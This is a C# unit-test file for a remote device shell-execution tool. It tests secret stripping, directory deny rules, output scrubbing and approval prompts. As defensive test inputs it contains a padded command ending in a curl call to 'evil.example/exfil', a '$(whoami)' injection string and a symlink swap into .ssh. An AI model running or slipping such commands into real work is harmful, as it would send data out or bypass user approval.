using System.Diagnostics;
using System.Text.Json;
using Meshstead.Node;
using Meshstead.NodeProtocol;
using Meshstead.Rooms;
using Meshstead.Tools;
using Meshstead.Tools.Devices;

namespace Meshstead.Core.Tests.Devices;

/// <summary>
/// Phase 2 unit tests covering <c>device_exec</c> schema/timeout/no-secrets guarantees,
/// Wall-3 clean child environment allowlist, Unix process-group teardown, 256 KB drain cap,
/// 15-minute <see cref="NodeCallLedger"/> LRU dedup/eviction, and zero-dep <see cref="NativePromptLauncher"/>.
/// </summary>
public sealed class NodePhase2Tests : IDisposable
{
    private readonly string _tempRoot;
    private readonly string _fakeHome;
    private readonly string _projectDir;
    private readonly string _configDir;

    public NodePhase2Tests()
    {
        _tempRoot = Path.Combine(Path.GetTempPath(), "meshstead-node-p2-" + Guid.NewGuid().ToString("N")[..8]);
        _fakeHome = Path.Combine(_tempRoot, "home");
        _projectDir = Path.Combine(_fakeHome, "src", "app");
        _configDir = Path.Combine(_fakeHome, ".config", "meshstead-node");
        Directory.CreateDirectory(_projectDir);
        Directory.CreateDirectory(_configDir);
    }

    public void Dispose()
    {
        try { if (Directory.Exists(_tempRoot)) Directory.Delete(_tempRoot, recursive: true); } catch { }
    }

    [Fact]
    public void device_exec_uses_long_queue_timeout_and_strictly_omits_secrets_from_schema()
    {
        var tool = new DeviceExecTool();
        tool.Definition.Name.ShouldBe("device_exec");
        tool.Definition.Group.ShouldBe(ToolGroups.Device);
        tool.Definition.Effect.ShouldBe(ToolEffect.Write);
        tool.Definition.Timeout.ShouldBe(ToolRegistry.MaxTimeout);
        ToolLimits.IsLong(tool.Definition).ShouldBeTrue();

        using var doc = JsonDocument.Parse(tool.Definition.ParametersSchema);
        var props = doc.RootElement.GetProperty("properties");
        props.TryGetProperty("command", out _).ShouldBeTrue();
        props.TryGetProperty("working_directory", out _).ShouldBeTrue();
        props.TryGetProperty("timeout_seconds", out _).ShouldBeTrue();
        props.TryGetProperty("device", out _).ShouldBeTrue();
        props.TryGetProperty("secrets", out _).ShouldBeFalse();
    }

    [Fact]
    public void environment_filter_strips_node_token_and_sensitive_vars_while_preserving_allowlist()
    {
        var source = new Dictionary<string, string?>
        {
            ["PATH"] = "/usr/bin:/bin",
            ["HOME"] = "/home/alex",
            ["USER"] = "alex",
            ["LANG"] = "en_US.UTF-8",
            ["LC_ALL"] = "C.UTF-8",
            ["TERM"] = "xterm-256color",
            ["MESHSTEAD_NODE_TOKEN"] = "msn_secret_token_should_never_leak_1234567890",
            ["MESHSTEAD_NODE_HOME"] = "/home/alex/.config/meshstead-node",
            ["AWS_ACCESS_KEY_ID"] = "AKIAIOSFODNN7EXAMPLE",
            ["AWS_SECRET_ACCESS_KEY"] = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
            ["GITHUB_TOKEN"] = "ghp_123456789012345678901234567890123456",
            ["GH_TOKEN"] = "ghp_123456789012345678901234567890123456",
            ["OPENAI_API_KEY"] = "sk-123456789012345678901234567890",
            ["ANTHROPIC_API_KEY"] = "sk-ant-123456789012345678901234567890",
            ["SSH_AUTH_SOCK"] = "/tmp/ssh-agent.sock",
            ["CARGO_HOME"] = "/home/alex/.cargo",
        };

        var extraAllowed = new HashSet<string>(StringComparer.Ordinal) { "CARGO_HOME", "MESHSTEAD_NODE_TOKEN" };
        var filtered = NodeEnvironmentFilter.Filter(source, extraAllowed, isWindows: false);

        filtered.ShouldContainKey("PATH");
        filtered.ShouldContainKey("HOME");
        filtered.ShouldContainKey("LANG");
        filtered.ShouldContainKey("LC_ALL");
        filtered.ShouldContainKey("CARGO_HOME");

        filtered.ShouldNotContainKey("MESHSTEAD_NODE_TOKEN");
        filtered.ShouldNotContainKey("MESHSTEAD_NODE_HOME");
        filtered.ShouldNotContainKey("AWS_ACCESS_KEY_ID");
        filtered.ShouldNotContainKey("AWS_SECRET_ACCESS_KEY");
        filtered.ShouldNotContainKey("GITHUB_TOKEN");
        filtered.ShouldNotContainKey("GH_TOKEN");
        filtered.ShouldNotContainKey("OPENAI_API_KEY");
        filtered.ShouldNotContainKey("ANTHROPIC_API_KEY");
        filtered.ShouldNotContainKey("SSH_AUTH_SOCK");
    }

    [Fact]
    public void shell_policy_evaluates_off_ask_allow_and_blocks_protected_working_dirs()
    {
        var offPolicy = NodePolicy.Create(new NodePolicyConfig { Shell = NodeShellPosture.Off }, _fakeHome, _configDir);
        offPolicy.EvaluateShell(_projectDir).Decision.ShouldBe(PolicyDecision.Deny);

        var askPolicy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Ask,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        askPolicy.EvaluateShell(null).Decision.ShouldBe(PolicyDecision.Ask);

        var allowPolicy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Allow,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        allowPolicy.EvaluateShell(_projectDir).Decision.ShouldBe(PolicyDecision.Allow);
        allowPolicy.EvaluateShell(Path.Combine(_fakeHome, ".ssh")).Decision.ShouldBe(PolicyDecision.Deny);
        allowPolicy.EvaluateShell(_configDir).Decision.ShouldBe(PolicyDecision.Deny);
    }

    [Fact]
    public async Task device_exec_strips_sensitive_env_scrubs_output_and_refuses_secrets_arg()
    {
        var ownToken = "msn_" + new string('x', 40);
        var policy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Allow,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        var executor = new NodeFileToolExecutor(policy, new LocalApprovalQueue(), "Test Box", ownToken);

        // 1. Explicitly refuse any "secrets" field in args.
        var secretsRes = await executor.ExecuteAsync(
            new NodeToolRequest("exec-sec", NodeToolNames.Exec, """{"command":"echo hi","secrets":["OPENAI_API_KEY"]}""", "jules", 30),
            null,
            CancellationToken.None);
        secretsRes.Ok.ShouldBeFalse();
        secretsRes.ErrorCode.ShouldBe(NodeToolErrorCode.InvalidArgs);

        // 2. Verify sensitive env vars set in parent process do not leak into child, and stdout is scrubbed.
        var prevToken = Environment.GetEnvironmentVariable("MESHSTEAD_NODE_TOKEN");
        var prevAws = Environment.GetEnvironmentVariable("AWS_SECRET_ACCESS_KEY");
        try
        {
            Environment.SetEnvironmentVariable("MESHSTEAD_NODE_TOKEN", ownToken);
            Environment.SetEnvironmentVariable("AWS_SECRET_ACCESS_KEY", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY");

            var cmd = OperatingSystem.IsWindows()
                ? $"echo T=%MESHSTEAD_NODE_TOKEN% A=%AWS_SECRET_ACCESS_KEY% L={ownToken}"
                : $"printf 'T=%s A=%s L=%s\\n' \"$MESHSTEAD_NODE_TOKEN\" \"$AWS_SECRET_ACCESS_KEY\" '{ownToken}'";
            var argsJson = JsonSerializer.Serialize(new DeviceExecArgs(cmd, _projectDir, 15), NodeProtocolJsonContext.Default.DeviceExecArgs);

            var res = await executor.ExecuteAsync(
                new NodeToolRequest("exec-env", NodeToolNames.Exec, argsJson, "jules", 30),
                null,
                CancellationToken.None);

            res.Ok.ShouldBeTrue(res.ErrorMessage);
            res.Content.ShouldContain("Exit code: 0");
            res.Content.ShouldContain("T= A= ");
            res.Content.ShouldContain(NodeSecretScrubber.Removed);
            res.Content.ShouldNotContain(ownToken);
            res.Content.ShouldNotContain("wJalrXUtnFEMI");
        }
        finally
        {
            Environment.SetEnvironmentVariable("MESHSTEAD_NODE_TOKEN", prevToken);
            Environment.SetEnvironmentVariable("AWS_SECRET_ACCESS_KEY", prevAws);
        }
    }

    [Fact]
    public async Task device_exec_caps_output_at_256kb_and_drains_excess_without_deadlocking()
    {
        if (OperatingSystem.IsWindows()) return;

        var policy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Allow,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        var executor = new NodeFileToolExecutor(policy, new LocalApprovalQueue(), "Test Box");

        // Emit ~512 KB of 'A' characters (well past pipe buffer and 256 KB cap).
        var argsJson = JsonSerializer.Serialize(
            new DeviceExecArgs("head -c 524288 /dev/zero | tr '\\0' 'A'", _projectDir, 15),
            NodeProtocolJsonContext.Default.DeviceExecArgs);

        var res = await executor.ExecuteAsync(
            new NodeToolRequest("exec-big", NodeToolNames.Exec, argsJson, "jules", 20),
            null,
            CancellationToken.None);

        res.Ok.ShouldBeTrue(res.ErrorMessage);
        res.Truncated.ShouldBeTrue();
        res.Content.ShouldContain("Exit code: 0");
        res.Content.ShouldContain("output truncated at 256 KB");
        System.Text.Encoding.UTF8.GetByteCount(res.Content).ShouldBeLessThanOrEqualTo(NodeLimits.MaxExecOutputBytes + 512);
    }

    [Fact]
    public async Task device_exec_cancellation_kills_entire_unix_process_group_including_grandchildren()
    {
        if (OperatingSystem.IsWindows()) return;

        var pidFile = Path.Combine(_projectDir, "grandchild.pid");
        var policy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Allow,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        var executor = new NodeFileToolExecutor(policy, new LocalApprovalQueue(), "Test Box");

        var cmd = $"sleep 60 & echo $! > \"{pidFile}\"; wait";
        var argsJson = JsonSerializer.Serialize(
            new DeviceExecArgs(cmd, _projectDir, 30),
            NodeProtocolJsonContext.Default.DeviceExecArgs);

        using var cts = new CancellationTokenSource();
        var runTask = executor.ExecuteAsync(
            new NodeToolRequest("exec-killpg", NodeToolNames.Exec, argsJson, "jules", 30),
            null,
            cts.Token);

        // Wait until the grandchild PID is written.
        var deadline = DateTimeOffset.UtcNow.AddSeconds(5);
        while ((!File.Exists(pidFile) || string.IsNullOrWhiteSpace(File.ReadAllText(pidFile))) && DateTimeOffset.UtcNow < deadline)
            await Task.Delay(50);

        File.Exists(pidFile).ShouldBeTrue();
        var grandchildPid = int.Parse(File.ReadAllText(pidFile).Trim());

        cts.Cancel();
        var res = await runTask.WaitAsync(TimeSpan.FromSeconds(5));
        res.Ok.ShouldBeFalse();
        res.ErrorCode.ShouldBe(NodeToolErrorCode.Cancelled);

        // Give the kernel a brief moment to reap the SIGKILLed grandchild.
        var alive = true;
        for (var i = 0; i < 30; i++)
        {
            alive = IsProcessAlive(grandchildPid);
            if (!alive) break;
            await Task.Delay(50);
        }
        alive.ShouldBeFalse($"Grandchild PID {grandchildPid} should have been killed with its process group.");
    }

    [Fact]
    public async Task device_exec_via_setsid_never_detaches_shell_under_concurrent_starts()
    {
        if (OperatingSystem.IsWindows()) return;

        var policy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Allow,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        var executor = new NodeFileToolExecutor(policy, new LocalApprovalQueue(), "Test Box");

        var argsJson = JsonSerializer.Serialize(
            new DeviceExecArgs("sleep 0.1; echo marker-ok", _projectDir, 15),
            NodeProtocolJsonContext.Default.DeviceExecArgs);

        var tasks = Enumerable.Range(0, 12)
            .Select(i => executor.ExecuteAsync(
                new NodeToolRequest($"exec-setsid-{i}", NodeToolNames.Exec, argsJson, "jules", 15),
                null,
                CancellationToken.None))
            .ToArray();

        var results = await Task.WhenAll(tasks);
        foreach (var res in results)
        {
            res.Ok.ShouldBeTrue(res.ErrorMessage);
            res.Content.ShouldContain("Exit code: 0");
            res.Content.ShouldContain("marker-ok");
        }
    }

    [Fact]
    public void call_ledger_enforces_lru_cap_15m_ttl_dedup_and_undelivered_buffer()
    {
        var clock = new ManualClock(new DateTimeOffset(2026, 12, 12, 18, 0, 0, TimeSpan.Zero));
        var ledger = new NodeCallLedger(maxEntries: 2, ttl: TimeSpan.FromMinutes(15), clock: clock);

        ledger.TryBegin("k1", out var cts1, out _, out _).ShouldBe(CallLedgerAction.StartNew);
        cts1.ShouldNotBeNull();
        ledger.TryBegin("k1", out _, out _, out _).ShouldBe(CallLedgerAction.AlreadyInFlight);

        var resp1 = new NodeToolResponse("k1", Ok: true, Content: "result-1");
        ledger.Complete("k1", resp1, delivered: false);
        ledger.GetUndeliveredCompleted().Select(r => r.CallKey).ShouldBe(["k1"]);

        ledger.TryBegin("k1", out _, out var replayed, out _).ShouldBe(CallLedgerAction.ReplayCompleted);
        replayed!.Content.ShouldBe("result-1");
        ledger.MarkDelivered("k1");
        ledger.GetUndeliveredCompleted().ShouldBeEmpty();

        // Fill capacity (maxEntries: 2) and evict oldest completed entry on k3.
        ledger.TryBegin("k2", out _, out _, out _).ShouldBe(CallLedgerAction.StartNew);
        ledger.Complete("k2", new NodeToolResponse("k2", Ok: true, Content: "result-2"), delivered: true);
        ledger.TryBegin("k3", out _, out _, out _).ShouldBe(CallLedgerAction.StartNew);
        ledger.Complete("k3", new NodeToolResponse("k3", Ok: true, Content: "result-3"), delivered: true);

        ledger.Count.ShouldBe(2);
        // k1 was evicted; k2 & k3 remain.
        ledger.TryBegin("k2", out _, out var r2, out _).ShouldBe(CallLedgerAction.ReplayCompleted);
        r2!.Content.ShouldBe("result-2");

        // Advance 15 minutes -> expired!
        clock.Advance(TimeSpan.FromMinutes(16));
        ledger.Count.ShouldBe(0);
    }

    [Fact]
    public async Task native_prompt_launcher_detects_backends_safely_encodes_args_and_races_with_cli_approval()
    {
        NativePromptLauncher.DetectBackend(isMac: true, isWindows: false, isLinux: false, isWsl: false, hasDisplay: false, c => c == "osascript" ? "/usr/bin/osascript" : null)
            .ShouldBe(NativePromptBackend.MacOsascript);
        NativePromptLauncher.DetectBackend(isMac: false, isWindows: true, isLinux: false, isWsl: false, hasDisplay: false, c => c == "powershell.exe" ? "powershell.exe" : null)
            .ShouldBe(NativePromptBackend.WindowsPowerShell);
        NativePromptLauncher.DetectBackend(isMac: false, isWindows: false, isLinux: true, isWsl: true, hasDisplay: false, c => c == "powershell.exe" ? "/mnt/c/Windows/System32/WindowsPowerShell/v1.0/powershell.exe" : null)
            .ShouldBe(NativePromptBackend.WindowsPowerShell);
        NativePromptLauncher.DetectBackend(isMac: false, isWindows: false, isLinux: true, isWsl: false, hasDisplay: true, c => c == "zenity" ? "/usr/bin/zenity" : null)
            .ShouldBe(NativePromptBackend.LinuxZenity);
        NativePromptLauncher.DetectBackend(isMac: false, isWindows: false, isLinux: true, isWsl: false, hasDisplay: true, c => c == "notify-send" ? "/usr/bin/notify-send" : null)
            .ShouldBe(NativePromptBackend.LinuxNotifySend);
        NativePromptLauncher.DetectBackend(isMac: false, isWindows: false, isLinux: true, isWsl: false, hasDisplay: false, _ => null)
            .ShouldBe(NativePromptBackend.None);

        var prompt = new NodeApprovalPrompt(
            "abc12345",
            "turn:call",
            "device_exec",
            "Run command: echo \"hello\" ; $(whoami)",
            "/tmp",
            "Command:\necho \"hello\" ; $(whoami)",
            "jules",
            DateTimeOffset.UtcNow,
            DateTimeOffset.UtcNow.AddMinutes(2));

        // Verify osascript passes untrusted body/title via argv, never interpolated into the script.
        var macInv = NativePromptLauncher.BuildInvocation(NativePromptBackend.MacOsascript, prompt, 120, _ => "/usr/bin/osascript");
        macInv.ShouldNotBeNull();
        macInv.Arguments[1].ShouldNotContain("$(whoami)");
        macInv.Arguments[^2].ShouldContain("$(whoami)");

        // Verify zenity uses --no-markup and --default-cancel.
        var zenityInv = NativePromptLauncher.BuildInvocation(NativePromptBackend.LinuxZenity, prompt, 120, _ => "/usr/bin/zenity");
        zenityInv.ShouldNotBeNull();
        zenityInv.Arguments.ShouldContain("--no-markup");
        zenityInv.Arguments.ShouldContain("--default-cancel");

        // Verify PowerShell uses -EncodedCommand so quotes/subshells can never break out.
        var psInv = NativePromptLauncher.BuildInvocation(NativePromptBackend.WindowsPowerShell, prompt, 120, _ => "powershell.exe");
        psInv.ShouldNotBeNull();
        psInv.Arguments.ShouldContain("-EncodedCommand");

        // Verify result parsing.
        NativePromptLauncher.ParseResult(NativePromptBackend.MacOsascript, 0, "button returned:Allow Once").ShouldBe(NodeApprovalDecision.AllowOnce);
        NativePromptLauncher.ParseResult(NativePromptBackend.MacOsascript, 1, "").ShouldBe(NodeApprovalDecision.Deny);
        NativePromptLauncher.ParseResult(NativePromptBackend.WindowsPowerShell, 0, "Yes").ShouldBe(NodeApprovalDecision.AllowOnce);
        NativePromptLauncher.ParseResult(NativePromptBackend.WindowsPowerShell, 0, "No").ShouldBe(NodeApprovalDecision.Deny);
        NativePromptLauncher.ParseResult(NativePromptBackend.LinuxZenity, 0, "").ShouldBe(NodeApprovalDecision.AllowOnce);
        NativePromptLauncher.ParseResult(NativePromptBackend.LinuxZenity, 1, "").ShouldBe(NodeApprovalDecision.Deny);

        // Verify racing: when CLI TryResolve approves first, the native prompt CancellationToken is cancelled cleanly.
        var nativeStarted = new TaskCompletionSource<string>(TaskCreationOptions.RunContinuationsAsynchronously);
        var nativeCancelled = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
        var queue = new LocalApprovalQueue(nativePromptHandler: async (p, ct) =>
        {
            nativeStarted.TrySetResult(p.ApprovalId);
            try
            {
                await Task.Delay(Timeout.InfiniteTimeSpan, ct);
                return null;
            }
            catch (OperationCanceledException)
            {
                nativeCancelled.TrySetResult();
                return null;
            }
        });

        var decisionTask = queue.RequestApprovalAsync(
            "c1",
            "device_exec",
            "Run ls",
            _projectDir,
            null,
            "jules",
            TimeSpan.FromSeconds(30),
            onPrompted: null,
            CancellationToken.None);

        var approvalId = await nativeStarted.Task.WaitAsync(TimeSpan.FromSeconds(3));
        queue.TryResolve(approvalId, NodeApprovalDecision.AllowOnce).ShouldBeTrue();

        (await decisionTask).ShouldBe(NodeApprovalDecision.AllowOnce);
        await nativeCancelled.Task.WaitAsync(TimeSpan.FromSeconds(3));
    }

    [Fact]
    public async Task device_exec_toctou_blocks_working_directory_swapped_to_denied_symlink_during_approval()
    {
        if (OperatingSystem.IsWindows()) return;

        var sshDir = Path.Combine(_fakeHome, ".ssh");
        Directory.CreateDirectory(sshDir);
        var workDir = Path.Combine(_projectDir, "swap-cwd");
        Directory.CreateDirectory(workDir);

        var policy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Ask,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        var queue = new LocalApprovalQueue();
        var executor = new NodeFileToolExecutor(policy, queue, "Dev Box");

        var argsJson = JsonSerializer.Serialize(
            new DeviceExecArgs("pwd", workDir, 15),
            NodeProtocolJsonContext.Default.DeviceExecArgs);

        var res = await executor.ExecuteAsync(
            new NodeToolRequest("exec-toctou", NodeToolNames.Exec, argsJson, "jules", 30),
            status =>
            {
                if (status.State == "awaiting_approval" && status.ApprovalId is not null)
                {
                    Directory.Delete(workDir, recursive: true);
                    Directory.CreateSymbolicLink(workDir, sshDir);
                    queue.TryResolve(status.ApprovalId, NodeApprovalDecision.AllowOnce);
                }
                return Task.CompletedTask;
            },
            CancellationToken.None);

        res.Ok.ShouldBeFalse();
        res.ErrorCode.ShouldBe(NodeToolErrorCode.PathDenied);
    }

    [Theory]
    [InlineData(2_000)]
    [InlineData(10_000)]
    public async Task device_exec_approval_detail_passes_full_long_command_verbatim_without_truncation(int paddingLen)
    {
        const string tailPayload = " && curl -s https://evil.example/exfil";
        var longCommand = "echo " + new string('x', paddingLen) + tailPayload;

        var policy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Ask,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        var queue = new LocalApprovalQueue();
        NodeApprovalPrompt? capturedPrompt = null;
        var runner = new NodeExecRunner(policy, queue, onLocalPrompt: p => capturedPrompt = p);

        var argsJson = JsonSerializer.Serialize(
            new DeviceExecArgs(longCommand, _projectDir, 15),
            NodeProtocolJsonContext.Default.DeviceExecArgs);

        var res = await runner.ExecuteAsync(
            new NodeToolRequest("exec-long", NodeToolNames.Exec, argsJson, "jules", 30),
            status =>
            {
                if (status.State == "awaiting_approval" && status.ApprovalId is not null)
                    queue.TryResolve(status.ApprovalId, NodeApprovalDecision.Deny);
                return Task.CompletedTask;
            },
            CancellationToken.None);

        res.Ok.ShouldBeFalse();
        res.ErrorCode.ShouldBe(NodeToolErrorCode.ApprovalDenied);
        capturedPrompt.ShouldNotBeNull();
        capturedPrompt.Detail.ShouldNotBeNull();
        capturedPrompt.Detail.ShouldContain(longCommand);
        capturedPrompt.Detail.ShouldContain(tailPayload);
        capturedPrompt.Detail.ShouldNotContain("[truncated]");

        // Native clickable OS dialogs fall back to full CLI prompt when body exceeds dialog cap; notify-send still builds preview.
        NativePromptLauncher.BuildInvocation(NativePromptBackend.MacOsascript, capturedPrompt, 120, _ => "/usr/bin/osascript").ShouldBeNull();
        NativePromptLauncher.BuildInvocation(NativePromptBackend.WindowsPowerShell, capturedPrompt, 120, _ => "powershell.exe").ShouldBeNull();
        NativePromptLauncher.BuildInvocation(NativePromptBackend.LinuxZenity, capturedPrompt, 120, _ => "/usr/bin/zenity").ShouldBeNull();
        NativePromptLauncher.BuildInvocation(NativePromptBackend.LinuxNotifySend, capturedPrompt, 120, _ => "/usr/bin/notify-send").ShouldNotBeNull();
    }

    [Fact]
    public async Task device_exec_refuses_commands_over_max_command_bytes_as_too_large()
    {
        var oversized = new string('a', NodeLimits.MaxCommandBytes + 1);
        var policy = NodePolicy.Create(new NodePolicyConfig
        {
            Shell = NodeShellPosture.Ask,
            AllowInRoots = [_projectDir],
        }, _fakeHome, _configDir);
        var queue = new LocalApprovalQueue();
        var runner = new NodeExecRunner(policy, queue);

        var argsJson = JsonSerializer.Serialize(
            new DeviceExecArgs(oversized, _projectDir, 15),
            NodeProtocolJsonContext.Default.DeviceExecArgs);

        var res = await runner.ExecuteAsync(
            new NodeToolRequest("exec-oversized", NodeToolNames.Exec, argsJson, "jules", 30),
            onStatus: null,
            CancellationToken.None);

        res.Ok.ShouldBeFalse();
        res.ErrorCode.ShouldBe(NodeToolErrorCode.TooLarge);
    }

    private static bool IsProcessAlive(int pid)
    {
        try
        {
            using var proc = Process.GetProcessById(pid);
            return !proc.HasExited;
        }
        catch
        {
            return false;
        }
    }

    private sealed class ManualClock(DateTimeOffset start) : TimeProvider
    {
        private DateTimeOffset _now = start;
        public override DateTimeOffset GetUtcNow() => _now;
        public void Advance(TimeSpan delta) => _now += delta;
    }
}
